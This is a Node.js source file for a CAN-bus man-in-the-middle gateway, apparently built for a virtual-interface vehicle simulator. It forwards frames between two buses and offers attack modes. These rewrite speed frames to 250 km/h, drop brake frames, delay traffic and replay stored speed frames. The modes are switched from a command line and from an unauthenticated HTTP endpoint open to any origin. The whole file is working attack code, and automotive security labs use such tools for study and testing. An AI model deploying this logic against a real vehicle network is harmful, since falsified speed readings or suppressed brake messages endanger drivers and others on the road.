const express = require("express");
const can = require("socketcan");

/* ============================
   CONFIGURATION
============================ */

const RX_INTERFACE = "vcan0"; // from simulator / ECUs
const TX_INTERFACE = "vcan1"; // to dashboard

let attackMode = "normal";
let loggingEnabled = false;

/* ============================
   CREATE CHANNELS
============================ */

const rxChannel = can.createRawChannel(RX_INTERFACE, true);
const txChannel = can.createRawChannel(TX_INTERFACE, true);

rxChannel.start();
txChannel.start();

printStatus();

/* ============================
   REPLAY STORAGE
============================ */

let storedFrame = null;

/* ============================
   MESSAGE HANDLER
============================ */

rxChannel.addListener("onMessage", function (frame) {
    if (loggingEnabled) {
        console.log("RX:", frame.id.toString(16), frame.data);
    }

    switch (attackMode) {
        case "modify_speed":
            if (frame.id === 0x100) {
                console.log("⚠ Speed modified to 250 km/h");
                frame.data[0] = 0xfa; // 250
            }
            txChannel.send(frame);
            break;

        case "drop_brake":
            if (frame.id === 0x200) {
                console.log("⚠ Brake frame dropped");
                return;
            }
            txChannel.send(frame);
            break;

        case "delay":
            setTimeout(() => {
                txChannel.send(frame);
            }, 2000);
            break;

        case "replay":
            if (frame.id === 0x100) {
                storedFrame = Buffer.from(frame.data);
            }
            txChannel.send(frame);
            break;

        case "normal":
        default:
            txChannel.send(frame);
            break;
    }
});

/* ============================
   REPLAY LOOP
============================ */

setInterval(() => {
    if (attackMode === "replay" && storedFrame) {
        console.log("⚠ Replaying stored speed frame");
        txChannel.send({
            id: 0x100,
            ext: false,
            data: storedFrame
        });
    }
}, 3000);

/* ============================
   CLI CONTROL
============================ */

process.stdin.setEncoding("utf8");

process.stdin.on("data", function (input) {
    const cmd = input.trim();

    switch (cmd) {
        case "normal":
        case "modify_speed":
        case "drop_brake":
        case "delay":
        case "replay":
            attackMode = cmd;
            console.log(">> Attack mode set to:", attackMode);
            break;

        case "log on":
            loggingEnabled = true;
            console.log(">> RX logging ENABLED");
            break;

        case "log off":
            loggingEnabled = false;
            console.log(">> RX logging DISABLED");
            break;

        case "status":
            printStatus();
            break;

        case "help":
            printHelp();
            break;

        default:
            console.log("Unknown command. Type 'help'");
    }
});

/* ============================
   HELP & STATUS
============================ */

function printStatus() {
    console.log("=================================");
    console.log(" MITM Gateway Running");
    console.log(" RX:", RX_INTERFACE);
    console.log(" TX:", TX_INTERFACE);
    console.log(" Attack Mode:", attackMode);
    console.log(" Logging:", loggingEnabled ? "ON" : "OFF");
    console.log(" Type 'help' for commands");
    console.log("=================================");
}

function printHelp() {
    console.log("Available commands:");
    console.log(" normal");
    console.log(" modify_speed");
    console.log(" drop_brake");
    console.log(" delay");
    console.log(" replay");
    console.log(" log on");
    console.log(" log off");
    console.log(" status");
}

/* ============================
   HTTP CONTROL SERVER
============================ */

const app = express();
const PORT = 4000;
app.use((req, res, next) => {
    res.header("Access-Control-Allow-Origin", "*");
    res.header("Access-Control-Allow-Headers", "Origin, X-Requested-With, Content-Type, Accept");
    next();
});

app.get("/mode/:type", (req, res) => {
    const mode = req.params.type;

    const validModes = ["normal", "modify_speed", "drop_brake", "delay", "replay"];

    if (validModes.includes(mode)) {
        attackMode = mode;
        console.log(">> Attack mode set to:", attackMode);
        return res.send(`Attack mode changed to ${attackMode}`);
    }

    res.status(400).send("Invalid mode");
});

app.get("/log/:state", (req, res) => {
    const state = req.params.state;

    if (state === "on") {
        loggingEnabled = true;
        console.log(">> Logging enabled");
        return res.send("Logging enabled");
    }

    if (state === "off") {
        loggingEnabled = false;
        console.log(">> Logging disabled");
        return res.send("Logging disabled");
    }

    res.status(400).send("Invalid log state");
});

app.get("/status", (req, res) => {
    res.json({
        attackMode,
        loggingEnabled
    });
});

app.listen(PORT, () => {
    console.log(`HTTP Control running at http://localhost:${PORT}`);
});
